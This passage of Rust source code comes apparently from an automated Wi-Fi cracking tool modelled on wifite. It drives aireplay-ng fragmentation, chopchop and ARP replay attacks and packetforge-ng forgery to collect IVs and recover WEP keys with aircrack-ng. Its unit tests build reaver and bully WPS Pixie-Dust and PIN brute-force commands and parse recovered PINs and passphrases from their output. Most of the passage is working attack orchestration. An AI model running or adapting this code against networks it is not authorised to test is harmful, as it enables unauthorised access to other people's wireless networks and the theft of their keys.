                                attack_label
                            ),
                            clients: cur_stats.clients.clone(),
                            ..Default::default()
                        });
                    }
                    Err(e) => return AttackOutcome::failure(&attack_id, e.to_string()),
                }
            }
            if let Some(xor_file) = find_latest_xor(&params.workdir) {
                if let Some(mut proc) = aireplay.take() {
                    proc.terminate(Duration::from_millis(300));
                }
                let Some(station) = client_mac.clone().or_else(|| own_mac.clone()) else {
                    return AttackOutcome::failure(
                        &attack_id,
                        format!(
                            "{} generated a .xor keystream but no authenticated client MAC is available for packetforge-ng.",
                            attack_label
                        ),
                    );
                };
                let forged_path = params.workdir.join("forged.cap");
                let _ = std::fs::remove_file(&forged_path);
                let pf_args = build_packetforge_command(
                    &params.interface,
                    &params.bssid,
                    &station,
                    &xor_file.to_string_lossy(),
                    &forged_path.to_string_lossy(),
                );
                on_progress(AttackProgress {
                    phase: "capturing".into(),
                    progress: 0.15,
                    message: format!(
                        "{}: keystream captured ({}) — forging ARP replay packet via packetforge-ng…",
                        attack_label,
                        xor_file
                            .file_name()
                            .and_then(|n| n.to_str())
                            .unwrap_or(".xor")
                    ),
                    clients: cur_stats.clients.clone(),
                    ..Default::default()
                });
                match run_simple(&pf_args, Some(&params.workdir), Duration::from_secs(10)) {
                    Ok((_ok, _log))
                        if forged_path.exists()
                            && std::fs::metadata(&forged_path)
                                .map(|m| m.len() > 0)
                                .unwrap_or(false) =>
                    {
                        forged_cap = Some(forged_path);
                        xor_phase = false;
                        current_attack_id = "forged_replay".into();
                        last_iv_change = Instant::now();
                        debug!(
                            "Forged ARP replay packet for {} from {}",
                            params.bssid,
                            xor_file.display()
                        );
                        on_progress(AttackProgress {
                            phase: "capturing".into(),
                            progress: 0.2,
                            message: format!(
                                "{}: forged ARP packet ready — replaying to generate IVs…",
                                attack_label
                            ),
                            clients: cur_stats.clients.clone(),
                            ..Default::default()
                        });
                    }
                    Ok((_, log)) => {
                        return AttackOutcome::failure(
                            &attack_id,
                            format!(
                                "packetforge-ng failed to forge a replay packet: {}",
                                tail_text(&log, 300)
                            ),
                        );
                    }
                    Err(e) => return AttackOutcome::failure(&attack_id, e.to_string()),
                }
            } else if let Some(ref mut proc) = aireplay {
                if matches!(proc.try_wait(), Ok(Some(_)) | Err(_)) {
                    let tail = proc.tail(400);
                    let ids = xor_file_hint(&params.workdir);
                    return AttackOutcome::failure(
                        &attack_id,
                        format!(
                            "aireplay-ng --{} exited before generating a .xor keystream ({}): {}",
                            attack_id,
                            ids,
                            if tail.is_empty() { "no output" } else { &tail }
                        ),
                    );
                }
            }
        } else {
            // Replay-style attacks: keep aireplay-ng alive (restart if it dies
            // via stale IV timeout or respawn on next loop).
            if aireplay.is_none() {
                let replay_str = forged_cap
                    .as_ref()
                    .map(|p| p.to_string_lossy().to_string());
                let args = match build_aireplay_command(
                    &params.interface,
                    &params.bssid,
                    &current_attack_id,
                    params.pps,
                    client_mac.as_deref(),
                    replay_str.as_deref(),
                ) {
                    Ok(args) => args,
                    Err(reason) => return AttackOutcome::failure(&attack_id, reason),
                };
                let mut cmd = command_from_args(&args);
                cmd.current_dir(&params.workdir);
                match ManagedChild::spawn(&mut cmd, "aireplay-ng") {
                    Ok(child) => {
                        aireplay = Some(child);
                        last_iv_change = Instant::now();
                        let client_desc = client_mac
                            .as_deref()
                            .map(|m| format!("client {}", m))
                            .unwrap_or_else(|| "broadcast / no client".into());
                        on_progress(AttackProgress {
                            phase: "capturing".into(),
                            progress: 0.2,
                            message: format!(
                                "{}: aireplay-ng {} running ({}{})…",
                                attack_label,
                                current_attack_id,
                                client_desc,
                                if fakeauth_ok { ", fakeauth OK" } else { "" }
                            ),
                            attempt: Some(1),
                            ivs: Some(total_ivs),
                            clients: cur_stats.clients.clone(),
                            ivs_path: ivs_path.as_ref().map(|p| p.to_string_lossy().to_string()),
                            ..Default::default()
                        });
                    }
                    Err(e) => return AttackOutcome::failure(&attack_id, e.to_string()),
                }
            }
            if let Some(ref mut proc) = aireplay {
                if matches!(proc.try_wait(), Ok(Some(_)) | Err(_)) {
                    let tail = proc.tail(300);
                    premature_exit = Some(format!(
                        "aireplay-ng {} exited early ({})",
                        current_attack_id,
                        if tail.is_empty() { "no output" } else { &tail }
                    ));
                    break;
                }
            }
            if params.stale_restart.as_secs() > 0
                && last_iv_change.elapsed() >= params.stale_restart
            {
                if let Some(mut proc) = aireplay.take() {
                    proc.terminate(Duration::from_millis(250));
                }
                last_iv_change = Instant::now();
                on_progress(AttackProgress {
                    phase: "capturing".into(),
                    progress: 0.3,
                    message: format!(
                        "{}: no new IVs for {}s — restarting aireplay-ng {}…",
                        attack_label,
                        params.stale_restart.as_secs(),
                        current_attack_id
                    ),
                    attempt: Some(1),
                    ivs: Some(total_ivs),
                    clients: cur_stats.clients.clone(),
                    ..Default::default()
                });
            }
        }

        if last_emit.elapsed() >= Duration::from_millis(700) {
            let stage = if xor_phase {
                format!("{} (building keystream)", attack_label)
            } else if current_attack_id == "forged_replay" {
                format!("{} → forged ARP replay", attack_label)
            } else {
                attack_label.clone()
            };
            let crack_txt = if aircrack.is_some() {
                " · aircrack-ng cracking"
            } else {
                ""
            };
            let client_txt = match client_mac.as_deref() {
                Some(mac) => format!("client {}", mac),
                None => "broadcast / no client".into(),
            };
            let progress = if xor_phase {
                0.15
            } else {
                (0.15
                    + 0.75
                        * (total_ivs as f32 / params.iv_threshold.max(1) as f32))
                    .clamp(0.15, 0.9)
            };
            on_progress(AttackProgress {
                phase: "capturing".into(),
                progress,
                message: format!(
                    "{} — {} IVs/{}{} · {} · {}{}",
                    stage,
                    total_ivs,
                    params.iv_threshold,
                    crack_txt,
                    client_txt,
                    if fakeauth_ok { "fakeauth OK" } else { "fakeauth failed" },
                    if xor_phase {
                        " · waiting for .xor".to_string()
                    } else {
                        String::new()
                    }
                ),
                attempt: Some(1),
                ivs: Some(total_ivs),
                clients: cur_stats.clients.clone(),
                ivs_path: ivs_path.as_ref().map(|p| p.to_string_lossy().to_string()),
                ..Default::default()
            });
            last_emit = Instant::now();
        }

        std::thread::sleep(Duration::from_millis(200));
    }

    drop(aireplay.take());
    drop(aircrack.take());
    drop(fakeauth_keeper.take());
    drop(airodump);

    if let Some(path) = find_latest_ivs(&params.workdir) {
        ivs_path = Some(path);
    }
    let ivs_count = total_ivs;
    let ivs_path_string = ivs_path.as_ref().map(|p| p.to_string_lossy().to_string());

    if stop_flag.load(Ordering::Relaxed) {
        return AttackOutcome {
            attack_id: attack_id.clone(),
            attack_name: attack_label.clone(),
            success: false,
            message: format!(
                "{} stopped — {} IVs collected{}",
                attack_label,
                ivs_count,
                ivs_path_string
                    .as_ref()
                    .map(|p| format!(" (saved: {})", p))
                    .unwrap_or_default()
            ),
            ivs_path: ivs_path_string,
            ivs_count: Some(ivs_count),
            ..Default::default()
        };
    }

    // Final offline cracking attempt against everything collected so far.
    if let Some(ref ivs_file) = ivs_path {
        let has_data = ivs_count > 0
            || std::fs::metadata(ivs_file)
                .map(|m| m.len() > 100)
                .unwrap_or(false);
        if has_data {
            let _ = std::fs::remove_file(&key_path);
            let args = build_aircrack_wep_command(
                &key_path.to_string_lossy(),
                &ivs_file.to_string_lossy(),
            );
            on_progress(AttackProgress {
                phase: "cracking".into(),
                progress: 0.95,
                message: format!(
                    "{}: final aircrack-ng pass on {} IVs ({})…",
                    attack_label,
                    ivs_count,
                    ivs_file.display()
                ),
                ivs: Some(ivs_count),
                ivs_path: ivs_path_string.clone(),
                ..Default::default()
            });
            let _ = run_simple(&args, Some(&params.workdir), Duration::from_secs(45));
            if let Some((hex, ascii)) = read_and_parse_key(&key_path) {
                return AttackOutcome {
                    attack_id: attack_id.clone(),
                    attack_name: attack_label.clone(),
                    success: true,
                    message: format!(
                        "{} cracked the WEP key after {} IVs — {}",
                        attack_label, ivs_count, hex
                    ),
                    key_hex: Some(hex),
                    key_ascii: ascii,
                    ivs_path: ivs_path_string,
                    ivs_count: Some(ivs_count),
                    ..Default::default()
                };
            }
        }
    }

    let reason = premature_exit.or(final_note);
    let message = match (reason, &ivs_path_string) {
        (Some(reason), Some(path)) => format!(
            "{} failed ({}). Collected {} IVs saved at {} — crack offline with aircrack-ng -a 1 {}.",
            attack_label, reason, ivs_count, path, path
        ),
        (Some(reason), None) => format!("{} failed: {}", attack_label, reason),
        (None, Some(path)) => format!(
            "{} collected {} IVs in {}s (threshold {}) — not enough to crack automatically. IVs saved at {} for offline aircrack-ng.",
            attack_label,
            ivs_count,
            params.timeout.as_secs(),
            params.iv_threshold,
            path
        ),
        (None, None) => format!(
            "{} did not collect any IVs within {}s.",
            attack_label,
            params.timeout.as_secs()
        ),
    };

    AttackOutcome {
        attack_id,
        attack_name: attack_label,
        success: false,
        message,
        ivs_path: ivs_path_string,
        ivs_count: Some(ivs_count),
        ..Default::default()
    }
}

fn xor_file_hint(dir: &Path) -> String {
    let count = std::fs::read_dir(dir)
        .map(|entries| {
            entries
                .flatten()
                .filter(|e| {
                    e.path()
                        .extension()
                        .and_then(|x| x.to_str())
                        .is_some_and(|x| x.eq_ignore_ascii_case("xor"))
                })
                .count()
        })
        .unwrap_or(0);
    if count == 0 {
        "no .xor file produced".into()
    } else {
        format!("{} .xor file(s) in workdir", count)
    }
}

// ─────────────────────────────────────────────────
// Tests
// ─────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn classifies_target_protocols() {
        assert_eq!(TargetProtocol::parse(Some("WEP")), TargetProtocol::Wep);
        assert_eq!(TargetProtocol::parse(Some("WPA2")), TargetProtocol::Wpa);
        assert_eq!(TargetProtocol::parse(Some("WPA")), TargetProtocol::Wpa);
        assert_eq!(
            TargetProtocol::parse(Some("WPA2/WPA3")),
            TargetProtocol::Wpa
        );
        assert_eq!(TargetProtocol::parse(Some("WPA3")), TargetProtocol::Wpa3);
        assert_eq!(TargetProtocol::parse(Some("WPA2-Ent")), TargetProtocol::Enterprise);
        assert_eq!(TargetProtocol::parse(Some("Open")), TargetProtocol::Open);
        assert_eq!(TargetProtocol::parse(None), TargetProtocol::Unknown);
    }

    #[test]
    fn normalizes_attack_aliases() {
        assert_eq!(canonical_attack_id("Pixie-Dust").as_deref(), Some(WPS_PIXIE));
        assert_eq!(canonical_attack_id("pin_bruteforce").as_deref(), Some(WPS_PIN));
        assert_eq!(canonical_attack_id("arpreplay").as_deref(), Some(ARP_REPLAY));
        assert_eq!(canonical_attack_id("fragment").as_deref(), Some(FRAGMENTATION));
        assert_eq!(canonical_attack_id("4way-handshake").as_deref(), Some(HANDSHAKE));
        assert_eq!(canonical_attack_id("nonsense"), None);
    }

    #[test]
    fn default_plan_wep_matches_wifite_order() {
        let plan = build_attack_plan(
            TargetProtocol::Wep,
            false,
            &AttackSelection::default(),
        );
        let ids: Vec<&str> = plan.attacks.iter().map(|a| a.id.as_str()).collect();
        assert_eq!(
            ids,
            vec![
                ARP_REPLAY,
                FRAGMENTATION,
                CHOPCHOP,
                CAFFE_LATTE,
                P0841,
                HIRTE
            ]
        );
        assert!(plan.note.is_none());
    }

    #[test]
    fn default_plan_wpa_with_and_without_wps() {
        let plain = build_attack_plan(
            TargetProtocol::Wpa,
            false,
            &AttackSelection::default(),
        );
        assert_eq!(
            plain
                .attacks
                .iter()
                .map(|a| a.id.as_str())
                .collect::<Vec<_>>(),
            vec![PMKID, HANDSHAKE]
        );

        let wps = build_attack_plan(
            TargetProtocol::Wpa,
            true,
            &AttackSelection::default(),
        );
        assert_eq!(
            wps.attacks
                .iter()
                .map(|a| a.id.as_str())
                .collect::<Vec<_>>(),
            vec![WPS_PIXIE, WPS_PIN, PMKID, HANDSHAKE]
        );
    }

    #[test]
    fn selection_can_exclude_and_force_attacks() {
        let selection = AttackSelection {
            auto_select: true,
            include: vec!["wps_pixie".into(), "wps_pin".into()],
            exclude: vec!["pmkid".into(), "handshake".into()],
        };
        // WPS explicitly forced even though beacon did not advertise WPS.
        let plan = build_attack_plan(TargetProtocol::Wpa, false, &selection);
        assert_eq!(
            plan.attacks
                .iter()
                .map(|a| a.id.as_str())
                .collect::<Vec<_>>(),
            vec![WPS_PIXIE, WPS_PIN]
        );
        assert!(plan
            .skipped
            .iter()
            .any(|s| s.id == PMKID && s.reason.contains("excluded")));
        assert!(plan.note.unwrap_or_default().contains("WPS was not observed"));
    }

    #[test]
    fn custom_selection_runs_only_included_compatible() {
        let selection = AttackSelection {
            auto_select: false,
            include: vec!["chopchop".into(), "hirte".into(), "pmkid".into(), "bogus".into()],
            exclude: vec![],
        };
        let plan = build_attack_plan(TargetProtocol::Wep, false, &selection);
        assert_eq!(
            plan.attacks
                .iter()
                .map(|a| a.id.as_str())
                .collect::<Vec<_>>(),
            vec![CHOPCHOP, HIRTE]
        );
        assert!(plan
            .skipped
            .iter()
            .any(|s| s.id == PMKID && s.reason.contains("incompatible")));
        assert!(plan
            .skipped
            .iter()
            .any(|s| s.id == "bogus" && s.reason.contains("unknown")));
    }

    #[test]
    fn open_network_has_no_plan_and_explains() {
        let plan = build_attack_plan(
            TargetProtocol::Open,
            false,
            &AttackSelection::default(),
        );
        assert!(plan.attacks.is_empty());
        assert!(plan.note.unwrap_or_default().contains("Open"));
    }

    #[test]
    fn builds_airodump_command() {
        let args = build_airodump_command("wlan0mon", "AA:BB:CC:DD:EE:FF", Some(6), "/tmp/wep/airodump");
        assert_eq!(args[0], "airodump-ng");
        assert!(args.windows(2).any(|w| w == ["-c", "6"]));
        assert!(args
            .windows(2)
            .any(|w| w == ["--output-format", "ivs,csv"]));
        assert!(args.windows(2).any(|w| w == ["-w", "/tmp/wep/airodump"]));
        let no_ch = build_airodump_command("wlan0mon", "AA:BB:CC:DD:EE:FF", None, "/tmp/x");
        assert!(!no_ch.iter().any(|a| a == "-c"));
    }

    #[test]
    fn builds_wep_aireplay_commands_like_wifite() {
        let arp = build_aireplay_command(
            "wlan0mon",
            "AA:BB:CC:DD:EE:FF",
            "arp_replay",
            600,
            Some("11:22:33:44:55:66"),
            None,
        )
        .unwrap();
        assert!(arp.iter().any(|a| a == "--arpreplay"));
        assert!(arp.windows(2).any(|w| w == ["-b", "AA:BB:CC:DD:EE:FF"]));
        assert!(arp.windows(2).any(|w| w == ["-h", "11:22:33:44:55:66"]));
        assert!(arp.windows(2).any(|w| w == ["-x", "600"]));
        assert_eq!(arp.last().map(String::as_str), Some("wlan0mon"));

        let chop = build_aireplay_command("wlan0mon", "AA:BB:CC:DD:EE:FF", "chopchop", 600, None, None).unwrap();
        assert!(chop.iter().any(|a| a == "--chopchop"));
        assert!(chop.iter().any(|a| a == "-F"));
        assert!(!chop.iter().any(|a| a == "-h"));

        let frag = build_aireplay_command("wlan0mon", "AA:BB:CC:DD:EE:FF", "fragmentation", 300, None, None).unwrap();
        assert!(frag.iter().any(|a| a == "--fragment"));
        assert!(frag.windows(2).any(|w| w == ["-m", "100"]));

        let p0841 = build_aireplay_command("wlan0mon", "AA:BB:CC:DD:EE:FF", "p0841", 600, None, None).unwrap();
        assert!(p0841.windows(2).any(|w| w == ["-c", "ff:ff:ff:ff:ff:ff"]));
        assert!(p0841.windows(2).any(|w| w == ["-p", "0841"]));

        let latte = build_aireplay_command(
            "wlan0mon",
            "AA:BB:CC:DD:EE:FF",
            "caffe_latte",
            600,
            Some("11:22:33:44:55:66"),
            None,
        )
        .unwrap();
        assert!(latte.iter().any(|a| a == "--caffe-latte"));
        assert!(build_aireplay_command("wlan0mon", "AA:BB:CC:DD:EE:FF", "caffe_latte", 600, None, None).is_err());

        let hirte = build_aireplay_command(
            "wlan0mon",
            "AA:BB:CC:DD:EE:FF",
            "hirte",
            600,
            Some("11:22:33:44:55:66"),
            None,
        )
        .unwrap();
        assert!(hirte.iter().any(|a| a == "--cfrag"));
        assert!(hirte.windows(2).any(|w| w == ["-h", "11:22:33:44:55:66"]));
        assert!(!hirte.iter().any(|a| a == "-b"));
        assert!(build_aireplay_command("wlan0mon", "AA:BB:CC:DD:EE:FF", "hirte", 600, None, None).is_err());

        let forged = build_aireplay_command(
            "wlan0mon",
            "AA:BB:CC:DD:EE:FF",
            "forged_replay",
            600,
            Some("11:22:33:44:55:66"),
            Some("/tmp/forged.cap"),
        )
        .unwrap();
        assert!(forged.windows(2).any(|w| w == ["-r", "/tmp/forged.cap"]));
        assert!(forged.iter().any(|a| a == "-F"));
    }

    #[test]
    fn builds_fakeauth_packetforge_and_aircrack_commands() {
        let fake = build_fakeauth_command("wlan0mon", "AA:BB:CC:DD:EE:FF", Some("Test WiFi"));
        assert!(fake.windows(2).any(|w| w == ["-1", "0"]));
        assert!(fake.windows(2).any(|w| w == ["-a", "AA:BB:CC:DD:EE:FF"]));
        assert!(fake.windows(2).any(|w| w == ["-e", "Test WiFi"]));
        assert_eq!(fake.last().map(String::as_str), Some("wlan0mon"));

        let keeper = build_fakeauth_keeper_command("wlan0mon", "AA:BB:CC:DD:EE:FF", None);
        assert!(keeper.windows(2).any(|w| w == ["--fakeauth", "30"]));
        assert!(keeper.iter().any(|a| a == "-Q"));

        let pf = build_packetforge_command(
            "wlan0mon",
            "AA:BB:CC:DD:EE:FF",
            "11:22:33:44:55:66",
            "/tmp/keystream.xor",
            "/tmp/forged.cap",
        );
        assert!(pf.windows(2).any(|w| w == ["-y", "/tmp/keystream.xor"]));
        assert!(pf.windows(2).any(|w| w == ["-w", "/tmp/forged.cap"]));
        assert!(pf.windows(2).any(|w| w == ["-k", "192.168.1.2"]));
        assert!(pf.windows(2).any(|w| w == ["-l", "192.168.1.100"]));

        let ac = build_aircrack_wep_command("/tmp/wepkey.txt", "/tmp/airodump-01.ivs");
        assert_eq!(ac[0], "aircrack-ng");
        assert!(ac.windows(2).any(|w| w == ["-a", "1"]));
        assert!(ac.windows(2).any(|w| w == ["-l", "/tmp/wepkey.txt"]));
        assert_eq!(ac.last().map(String::as_str), Some("/tmp/airodump-01.ivs"));
    }

    #[test]
    fn builds_wps_reaver_and_bully_commands() {
        let reaver_pixie = build_reaver_command(
            "wlan0mon",
            "AA:BB:CC:DD:EE:FF",
            Some(6),
            true,
            false,
            Some("/tmp/session.wpc"),
        );
        assert_eq!(reaver_pixie[0], "reaver");
        assert!(reaver_pixie.windows(2).any(|w| w == ["--interface", "wlan0mon"]));
        assert!(reaver_pixie.windows(2).any(|w| w == ["--bssid", "AA:BB:CC:DD:EE:FF"]));
        assert!(reaver_pixie.windows(2).any(|w| w == ["--channel", "6"]));
        assert!(reaver_pixie.iter().any(|a| a == "-K"));
        assert!(reaver_pixie.iter().any(|a| a == "-N"));
        assert!(reaver_pixie.windows(2).any(|w| w == ["-s", "/tmp/session.wpc"]));
        assert!(!reaver_pixie.iter().any(|a| a == "-L"));

        let reaver_pin = build_reaver_command("wlan0mon", "AA:BB:CC:DD:EE:FF", None, false, true, None);
        assert!(!reaver_pin.iter().any(|a| a == "-K"));
        assert!(reaver_pin.iter().any(|a| a == "-L"));
        assert!(!reaver_pin.iter().any(|a| a == "--channel"));

        let bully_pixie = build_bully_command("wlan0mon", "AA:BB:CC:DD:EE:FF", Some(11), true, false);
        assert_eq!(bully_pixie[0], "bully");
        assert!(bully_pixie.windows(2).any(|w| w == ["--channel", "11"]));
        assert!(bully_pixie.iter().any(|a| a == "--pixiewps"));
        assert!(bully_pixie.iter().any(|a| a == "--force"));
        assert!(bully_pixie.iter().any(|a| a == "--nofcs"));
        assert_eq!(bully_pixie.last().map(String::as_str), Some("wlan0mon"));

        let bully_pin = build_bully_command("wlan0mon", "AA:BB:CC:DD:EE:FF", None, false, true);
        assert!(!bully_pin.iter().any(|a| a == "--pixiewps"));
        assert!(bully_pin.iter().any(|a| a == "-L"));
    }

    #[test]
    fn parses_airodump_csv_ivs_and_clients() {
        let csv = "\
BSSID, First time seen, Last time seen, channel, Speed, Privacy, Cipher, Authentication, Power, # beacons, # IV, LAN IP, ID-length, ESSID, Key\r
AA:BB:CC:DD:EE:FF, 2026-01-01 00:00:00, 2026-01-01 00:00:10, 6, 54e, WEP, WEP, , -58, 2, 12345, 0.0.0.0, 9, Test Router, \r
\r
Station MAC, First time seen, Last time seen, Power, # packets, BSSID, Probed ESSIDs\r
11:22:33:44:55:66, 2026-01-01 00:00:00, 2026-01-01 00:00:10, -50, 10, AA:BB:CC:DD:EE:FF, \r
77:88:99:AA:BB:CC, 2026-01-01 00:00:00, 2026-01-01 00:00:10, -70, 2, (not associated), Other\r
";
        let stats = parse_airodump_csv(csv, "aa:bb:cc:dd:ee:ff");
        assert!(stats.found);
        assert_eq!(stats.channel, Some(6));
        assert_eq!(stats.ivs, 12345);
        assert_eq!(stats.essid, "Test Router");
        assert_eq!(stats.clients, vec!["11:22:33:44:55:66"]);
        assert!(parse_airodump_csv(csv, "00:00:00:00:00:00").found == false);
    }

    #[test]
    fn parses_aircrack_hex_and_ascii_keys() {
        assert_eq!(
            parse_aircrack_key_hex("756E636C65\n"),
            Some(("75:6E:63:6C:65".to_string(), Some("uncle".to_string())))
        );
        let (hex, ascii) = parse_aircrack_key_hex("A1B1C1D1E1").unwrap();
        assert_eq!(hex, "A1:B1:C1:D1:E1");
        assert!(ascii.is_none());
        assert!(parse_aircrack_key_hex("zz").is_none());
        assert!(parse_aircrack_key_hex("abc").is_none());
    }

    #[test]
    fn parses_reaver_output_formats() {
        let pixie = "\
[Pixie-Dust]
[Pixie-Dust]   [+] WPS pin:    12345678
Running reaver with the correct pin, wait ...
[+] WPS PIN: '12345678'
[+] WPA PSK: 'Test PSK'
[+] AP SSID: 'Test Router'
";
        let parsed = parse_wps_output(pixie);
        assert_eq!(parsed.pin.as_deref(), Some("12345678"));
        assert_eq!(parsed.psk.as_deref(), Some("Test PSK"));
        assert_eq!(parsed.ssid.as_deref(), Some("Test Router"));
        assert!(parsed.failure.is_none());

        let locked = "Detected AP rate limiting, waiting 60 seconds before re-trying\n";
        let parsed = parse_wps_output(locked);
        assert!(parsed.locked);

        let failed = "[!] WPS pin not found\n";
        let parsed = parse_wps_output(failed);
        assert!(parsed.failure.is_some());

        let pinning = "Trying pin \"12345670\"\n[+] 12.34% complete @ 2026-01-01 (42 seconds/pin)\n";
        let parsed = parse_wps_output(pinning);
        assert_eq!(parsed.attempts, 1);
        assert!((parsed.percent - 12.34).abs() < 0.001);
    }

    #[test]
    fn parses_bully_output_formats() {
        let text = "Pin is '12345678', key is 'supersecret'\n";
        let parsed = parse_wps_output(text);
        assert_eq!(parsed.pin.as_deref(), Some("12345678"));
        assert_eq!(parsed.psk.as_deref(), Some("supersecret"));

        let key_only = "PIN : '12345678'\nKEY : 'anotherpsk'\n";
        let parsed = parse_wps_output(key_only);
        assert_eq!(parsed.pin.as_deref(), Some("12345678"));
        assert_eq!(parsed.psk.as_deref(), Some("anotherpsk"));

        let pixie = "[Pixie-Dust] PIN FOUND: '87654321'\n";
        let parsed = parse_wps_output(pixie);
        assert_eq!(parsed.pin.as_deref(), Some("87654321"));

        let lockout = "WPS lockout reported, sleeping for 43 seconds\n";
        assert!(parse_wps_output(lockout).locked);

        let tried = "Run time 00:01:23, pins tested 42\nNext pin '12345670'\nTx( M6 ) = 'Pin1Bad' Next pin '12345671'\n";
        let parsed = parse_wps_output(tried);
        assert_eq!(parsed.attempts, 42);
        assert_eq!(parsed.first_half_pin.as_deref(), Some("1234"));
    }

    #[test]
    fn parses_tshark_messages_for_target_bssid() {
        let output = "\
    5 2.111057468 72:13:01:38:8b:29 → 78:f9:44:ae:7d:f7 EAPOL 185 Key (Message 1 of 4)
    6 2.112947636 78:f9:44:ae:7d:f7 → 72:13:01:38:8b:29 EAPOL 185 Key (Message 2 of 4)
    7 2.115322928 72:13:01:38:8b:29 → 78:f9:44:ae:7d:f7 EAPOL 185 Key (Message 3 of 4)
    8 2.117361291 78:f9:44:ae:7d:f7 → 72:13:01:38:8b:29 EAPOL 155 Key (Message 4 of 4)
";
        assert_eq!(
            parse_tshark_messages(output, "72:13:01:38:8b:29"),
            vec![1, 2, 3, 4]
        );
        assert!(parse_tshark_messages(output, "aa:bb:cc:dd:ee:ff").is_empty());
    }

    #[test]
    fn normalizes_wep_and_wps_options() {
        let opts = WepOptions {
            pps: 0,
            iv_threshold: 1,
            timeout_secs: 1,
            crack_restart_secs: 0,
            stale_restart_secs: 999,
        }
        .normalized();
        assert_eq!(opts.pps, 1);
        assert_eq!(opts.iv_threshold, 500);
        assert_eq!(opts.timeout_secs, 10);
        assert_eq!(opts.crack_restart_secs, 5);
        assert_eq!(opts.stale_restart_secs, 120);

        let wps = WpsOptions {
            tool: " REAVER ".into(),
            pixie_timeout_secs: 1,
            ignore_locks: true,
        }
        .normalized();
        assert_eq!(wps.tool, "reaver");
        assert_eq!(wps.pixie_timeout_secs, 10);
        assert!(wps.ignore_locks);

        let unknown = WpsOptions {
            tool: "whatever".into(),
            ..Default::default()
        }
        .normalized();
        assert_eq!(unknown.tool, "auto");
    }
}
